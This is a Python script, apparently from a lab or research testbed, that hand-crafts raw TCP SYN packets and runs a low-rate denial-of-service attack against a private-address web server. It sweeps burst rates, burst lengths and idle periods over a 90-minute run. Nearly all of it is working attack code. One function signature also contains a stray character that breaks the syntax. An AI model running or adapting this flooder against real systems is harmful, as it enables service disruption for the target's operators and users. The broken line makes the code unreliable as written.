#!/usr/bin/env python3

import socket
import time
import random
import struct
from itertools import product

# ------------------ Generic LDoS driver (R, L, T) ------------------
def ldos_driver_with_combinations(
    send_func,
    target_ip,
    target_port,a
    duration,
    burst_rate_range,
    burst_time_range,
    idle_time_range
):
    for burst_rate, burst_time, idle_time in product(
        burst_rate_range, burst_time_range, idle_time_range
    ):
        print(f"[Trans LDoS] R={burst_rate} pkt/s, L={burst_time}s, idle={idle_time}s")
        start_time = time.time()
        while time.time() - start_time < duration:
            burst_start = time.time()
            while time.time() - burst_start < burst_time:
                send_func(target_ip, target_port)
                time.sleep(1 / burst_rate)
            print("[Trans LDoS] Silent period")
            time.sleep(idle_time)
        print(f"[Trans LDoS] Done with R={burst_rate}, L={burst_time}, T={burst_time + idle_time}")

# ------------------ Raw TCP SYN helpers ------------------
def checksum(msg):
    s = 0
    for i in range(0, len(msg), 2):
        w = (msg[i] << 8) + (msg[i + 1] if i + 1 < len(msg) else 0)
        s = s + w
    s = (s >> 16) + (s & 0xffff)
    s = s + (s >> 16)
    return ~s & 0xffff

def create_ip_header(src_ip, dst_ip):
    ip_ihl = 5
    ip_ver = 4
    ip_tos = 0
    ip_tot_len = 20 + 20
    ip_id = random.randint(0, 65535)
    ip_frag_off = 0
    ip_ttl = 64
    ip_proto = socket.IPPROTO_TCP
    ip_check = 0
    ip_saddr = socket.inet_aton(src_ip)
    ip_daddr = socket.inet_aton(dst_ip)
    ip_ihl_ver = (ip_ver << 4) + ip_ihl

    ip_header = struct.pack(
        '!BBHHHBBH4s4s',
        ip_ihl_ver, ip_tos, ip_tot_len, ip_id,
        ip_frag_off, ip_ttl, ip_proto, ip_check,
        ip_saddr, ip_daddr
    )
    ip_check = checksum(ip_header)
    ip_header = struct.pack(
        '!BBHHHBBH4s4s',
        ip_ihl_ver, ip_tos, ip_tot_len, ip_id,
        ip_frag_off, ip_ttl, ip_proto, ip_check,
        ip_saddr, ip_daddr
    )
    return ip_header

def create_tcp_header(src_ip, dst_ip, src_port, dst_port):
    tcp_seq = 0
    tcp_ack_seq = 0
    tcp_doff = 5
    tcp_flags = 0x02  # SYN
    tcp_window = socket.htons(5840)
    tcp_check = 0
    tcp_urg_ptr = 0
    tcp_offset_res = (tcp_doff << 4) + 0

    tcp_header = struct.pack(
        '!HHLLBBHHH',
        src_port, dst_port, tcp_seq, tcp_ack_seq,
        tcp_offset_res, tcp_flags, tcp_window,
        tcp_check, tcp_urg_ptr
    )

    placeholder = 0
    protocol = socket.IPPROTO_TCP
    tcp_length = len(tcp_header)

    pseudo_header = struct.pack(
        '!4s4sBBH',
        socket.inet_aton(src_ip), socket.inet_aton(dst_ip),
        placeholder, protocol, tcp_length
    )
    psh = pseudo_header + tcp_header
    tcp_check = checksum(psh)

    tcp_header = struct.pack(
        '!HHLLBBHHH',
        src_port, dst_port, tcp_seq, tcp_ack_seq,
        tcp_offset_res, tcp_flags, tcp_window,
        tcp_check, tcp_urg_ptr
    )
    return tcp_header

def send_syn_packet(sock, src_ip, dst_ip, src_port, dst_port):
    ip_header = create_ip_header(src_ip, dst_ip)
    tcp_header = create_tcp_header(src_ip, dst_ip, src_port, dst_port)
    packet = ip_header + tcp_header
    sock.sendto(packet, (dst_ip, 0))

# We keep a global raw socket for efficiency
sock = None

def init_raw_socket():
    global sock
    if sock is None:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)

# ------------------ Transport-layer packet (SYN) ------------------
def send_trans_packet(dest_ip, dest_port):
    init_raw_socket()
    src_ip = "10.0.0.1"
    src_port = random.randint(1024, 65535)
    send_syn_packet(sock, src_ip, dest_ip, src_port, dest_port)

# ------------------ Main ------------------
def main():
    target_ip = "10.0.0.37"
    target_port = 80

    burst_rate_range = [15, 20, 25, 30, 35, 60, 100]
    burst_time_range = [0.1, 0.2]
    idle_time_range = [1.0, 2.0]
    attack_duration = 5400

    ldos_driver_with_combinations(
        send_trans_packet,
        target_ip,
        target_port,
        attack_duration,
        burst_rate_range,
        burst_time_range,
        idle_time_range
    )

if __name__ == "__main__":
    main()

